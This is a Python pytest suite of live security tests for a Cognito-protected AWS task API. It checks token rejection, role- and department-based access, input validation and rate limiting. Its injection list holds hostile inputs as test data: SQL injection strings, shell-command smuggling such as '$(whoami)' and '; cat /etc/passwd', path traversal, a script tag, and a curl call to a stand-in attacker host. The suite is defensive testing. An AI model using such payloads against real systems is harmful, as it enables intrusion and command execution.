"""LIVE API security tests (Member 3). Run them AFTER the API is deployed.

These tests call the real API in AWS. They are skipped automatically when the
environment variables below are not set (so CI does not fail without secrets).

    export API_URL="$(terraform output -raw api_invoke_url)"
    export CLIENT_ID="$(terraform output -raw cognito_app_client_id)"
    read -s -p "Test password: " TEST_PASSWORD; export TEST_PASSWORD
    pytest tests/api_security -v -s

Test users (create them once, see the guide):
    usera      standard-user   department=finance
    userb      standard-user   department=hr
    auditor1   admin-auditor   department=finance
"""
import base64
import json
import os
from concurrent.futures import ThreadPoolExecutor

import boto3
import pytest
import requests

API_URL = os.environ.get("API_URL", "").rstrip("/")
CLIENT_ID = os.environ.get("CLIENT_ID", "")
PASSWORD = os.environ.get("TEST_PASSWORD", "")
REGION = os.environ.get("AWS_REGION", "us-east-1")

pytestmark = pytest.mark.skipif(
    not (API_URL and CLIENT_ID and PASSWORD),
    reason="Set API_URL, CLIENT_ID and TEST_PASSWORD to run the live tests",
)


def login(username):
    """Sign in to Cognito and return the ID token (it holds our custom claims)."""
    client = boto3.client("cognito-idp", region_name=REGION)
    result = client.initiate_auth(
        ClientId=CLIENT_ID,
        AuthFlow="USER_PASSWORD_AUTH",
        AuthParameters={"USERNAME": username, "PASSWORD": PASSWORD},
    )
    return result["AuthenticationResult"]["IdToken"]


def claims_of(token):
    payload = token.split(".")[1]
    payload += "=" * (-len(payload) % 4)
    return json.loads(base64.urlsafe_b64decode(payload))


def call(method, path, token=None, **kwargs):
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = token  # raw token, no "Bearer " (REST API)
    return requests.request(method, API_URL + path, headers=headers, timeout=20, **kwargs)


@pytest.fixture(scope="module")
def token_a():
    return login(os.environ.get("USER_A", "usera"))


@pytest.fixture(scope="module")
def token_b():
    return login(os.environ.get("USER_B", "userb"))


@pytest.fixture(scope="module")
def token_auditor():
    return login(os.environ.get("AUDITOR", "auditor1"))


@pytest.fixture(scope="module")
def task_of_a(token_a):
    response = call("POST", "/tasks", token_a, json={"title": "Security test task"})
    assert response.status_code == 201, response.text
    return response.json()["task"]


# ----------------------------------------------------- 1. missing/bad tokens
def test_no_token_returns_401():
    assert call("GET", "/tasks").status_code == 401


def test_garbage_token_returns_401():
    assert call("GET", "/tasks", "abc.def.ghi").status_code == 401


def test_tampered_token_returns_401(token_a):
    head, payload, signature = token_a.split(".")
    tampered = f"{head}.{payload[:-4]}AAAA.{signature}"
    assert call("GET", "/tasks", tampered).status_code == 401


# ------------------------------------------------- 2. roles (RBAC) and ABAC
def test_standard_user_cannot_use_auditor_listing(token_a, token_b):
    other_sub = claims_of(token_b)["sub"]
    response = call("GET", f"/tasks?user_sub={other_sub}", token_a)
    assert response.status_code == 403


def test_user_b_cannot_read_user_a_task(token_b, task_of_a):
    response = call("GET", f"/tasks/{task_of_a['task_id']}", token_b)
    assert response.status_code == 403


def test_owner_can_read_own_task(token_a, task_of_a):
    response = call("GET", f"/tasks/{task_of_a['task_id']}", token_a)
    assert response.status_code == 200


def test_auditor_same_department_can_read(token_auditor, task_of_a):
    # usera and auditor1 are both in department "finance"
    response = call("GET", f"/tasks/{task_of_a['task_id']}", token_auditor)
    assert response.status_code == 200


def test_token_has_expected_claims(token_a):
    claims = claims_of(token_a)
    assert claims["custom:department"] == "finance"
    assert "standard-user" in claims["cognito:groups"]


# ------------------------------------------------------ 3. injection payloads
# 400 = our Lambda validation blocked it. 403 = the WAF blocked it first.
# Both are good. 200/201/500 would be a FAILURE.
BAD_TITLES = [
    "' OR '1'='1",
    "admin'; DROP TABLE tasks;--",
    "1; cat /etc/passwd",
    "$(whoami)",
    "`id`",
    "| ls -la",
    "&& curl http://evil.example",
    "<script>alert(1)</script>",
    "../../etc/passwd",
]


@pytest.mark.parametrize("title", BAD_TITLES)
def test_injection_in_title_is_blocked(token_a, title):
    response = call("POST", "/tasks", token_a, json={"title": title})
    assert response.status_code in (400, 403), response.text


@pytest.mark.parametrize("title", [{"$ne": None}, {"$gt": ""}, {"$where": "1==1"}])
def test_nosql_operator_objects_are_blocked(token_a, title):
    response = call("POST", "/tasks", token_a, json={"title": title})
    assert response.status_code in (400, 403), response.text


def test_body_cannot_choose_the_owner(token_a, token_b):
    victim = claims_of(token_b)["sub"]
    response = call("POST", "/tasks", token_a, json={"title": "x", "user_sub": victim})
    assert response.status_code in (400, 403)


def test_bad_task_id_is_blocked(token_a):
    assert call("GET", "/tasks/not-a-uuid", token_a).status_code in (400, 403)


# ------------------------------------------------------- 4. flood / rate limit
@pytest.mark.skipif(os.environ.get("RUN_BURST") != "1", reason="Set RUN_BURST=1 to run")
def test_burst_is_limited(token_a):
    """Sends 600 fast requests. WAF should answer 403, API throttling 429.
    WARNING: your own IP may be blocked for a few minutes after this."""

    def hit(_):
        return call("GET", "/tasks", token_a).status_code

    with ThreadPoolExecutor(max_workers=30) as pool:
        codes = list(pool.map(hit, range(600)))
    blocked = [c for c in codes if c in (403, 429)]
    print(f"\nstatus codes: 200={codes.count(200)} 403={codes.count(403)} 429={codes.count(429)}")
    assert blocked, "No request was limited - check WAF rate rule and API throttling"
